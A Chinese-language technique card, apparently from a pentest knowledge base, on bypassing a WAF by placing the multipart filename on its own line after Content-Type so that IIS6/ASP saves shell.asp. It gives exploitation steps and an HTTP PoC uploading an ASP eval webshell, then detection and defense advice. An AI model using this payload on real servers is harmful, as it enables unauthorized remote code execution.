---
id: web-generic-file-upload-filename-after-content-type-line-waf-bypass
title: multipart 把 filename 挪出 Content-Disposition 行、单起一行放在 Content-Type 之后：WAF 取不到文件名，IIS6/ASP 仍按 shell.asp 落盘
type: scenario
domain: web
path: web/generic/file-upload
technique: multipart-filename-separate-line-after-content-type-waf-bypass
tags:
- web
- file-upload
- waf-bypass
- multipart
- parser-differential
- filename
- iis6
- asp
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1539
  verified_at: '2026-12-22T16:37:12+08:00'
  notes: 已对照原文与 05 图核对：Content-Disposition 行只写 form-data; name=file1; 不带 filename，filename=shell.asp 单起一行置于 Content-Type 之后，IIS6/ASP 响应 File shell.asp Success Upload ! 与卡一致；dedup 4 个 likely_duplicate（重复 Content-Disposition、空参数段、filePath 参数、多 part 只查首个）逐一比对均非同链，append_scenario 理由成立。未在目标环境复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-filename-after-content-type-line-waf-bypass/
draft: false
kb_aliases:
- filename 另起一行
- filename 放在 Content-Type 之后
- Content-Disposition 不带 filename
- filename 单独一行
- 上传 part 头行序变形
- IIS6 filename 行解析
---

## 一句话结论

multipart 上传的 part 头里，`Content-Disposition` 行只写 `form-data; name="file1";`（不带 filename），把 `filename="shell.asp"` 单起一行挪到 `Content-Type: application/octet-stream` 之后：只按 `Content-Disposition` 行提取文件名的 WAF 认为该 part 没有文件名而放行，而 IIS6（原文环境 Win2k3 + IIS6.0 + ASP）仍会从 part 头中解析出 filename 并按 `shell.asp` 落盘，恶意 ASP 文件上传成功。

## 原理

- 标准 multipart part 头把 `filename="..."` 写在 `Content-Disposition: form-data; name="..."; filename="..."` 同一行，再跟一行 `Content-Type`。绝大多数 WAF/检测引擎默认按这一固定布局解析：只在 `Content-Disposition` 行上用正则找 `filename=`。
- 本构造把 part 头拆成三行：
  ```
  Content-Disposition: form-data; name="file1";
  Content-Type: application/octet-stream
  filename="shell.asp"
  ```
  WAF 在 `Content-Disposition` 行里取不到 filename，认为该 part 没有文件名（不是可检测的文件），不触发后缀/内容检测，直接放行。
- 后端侧：IIS6 的 multipart 解析器按行读取 part 头，`filename="shell.asp"` 作为独立的一行仍被当作该 part 的 filename 接收，文件按 `shell.asp` 落盘（原文响应：`File shell.asp Success Upload !`）。
- 本质是 WAF 与后端对 multipart 头「filename 出现在哪一行」的解析差异，与扩展名黑名单本身无关；同族还有重复 Content-Disposition、Content-Disposition 空段、无引号 filename 等变形。

## 触发条件

- 上传点为 multipart/form-data，前置 WAF 只在 `Content-Disposition` 行内提取 filename（原文测试环境为 Win2k3 + IIS6.0 + ASP）。
- 后端解析器容忍 part 头行序变形、能从其他行取到 `filename=`（原文 IIS6 实测成功）。
- 上传目录 Web 可访问且 `.asp` 被解析执行；攻击者可改包。

## 利用步骤

1. 先上传 `shell.asp` 确认被 WAF 拦截。
2. 抓包，把 part 头改为：`Content-Disposition: form-data; name="file1";` → `Content-Type: application/octet-stream` → `filename="shell.asp"` 三行，正文放 ASP webshell。
3. 发送：WAF 取不到 filename 放行，IIS6 按 shell.asp 落盘。
4. 访问上传路径确认 ASP 执行。

## PoC

```http
POST /form/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=---------------------------4714631421141173021852555099
Content-Length: 255

-----------------------------4714631421141173021852555099
Content-Disposition: form-data; name="file1";
Content-Type: application/octet-stream
filename="shell.asp"

<%eval request("a")%>
-----------------------------4714631421141173021852555099--
```

原文 Win2k3 + IIS6.0 + ASP 环境响应：`File shell.asp Success Upload !`。

## 变体与关联

- 关联：[[web-generic-file-upload-content-disposition-empty-segment-filename-waf-miss]]（name 后插 `;;` 空段让 WAF 判无 filename）、[[web-generic-file-upload-multipart-duplicate-filename-waf-aspx-bypass]]（重复 Content-Disposition/filename）、[[web-generic-file-upload-nonstandard-filename-header-line-parser]]（完全不用 multipart 的裸 `filename:` 头行）、[[web-generic-file-upload-php-content-disposition-parser-differential-waf-bypass]]（PHP rfc1867 解析差异）。
- 变体：filename 行也可放在 `Content-Disposition` 之前或夹在其他 part 头行之间；不同后端容忍度需实测。
- 边界：现代 WAF 通常在整段 part 头里搜索 `filename=`，对这类畸形头会直接告警/拒绝；IIS6 以外的后端未在原文验证。原文未标注受影响版本区间。

## 检测与防御

- 检测：part 头中出现「`Content-Disposition` 行无 filename、而后续头行含 `filename=`」的畸形结构；上传日志按 part 记录原始头部。
- 防御：WAF 按 RFC 完整解析 part 头并对缺 filename 的 `Content-Disposition` 拒绝；上传组件严格校验头结构；淘汰 IIS6；上传目录禁止脚本解析、服务端随机重命名。
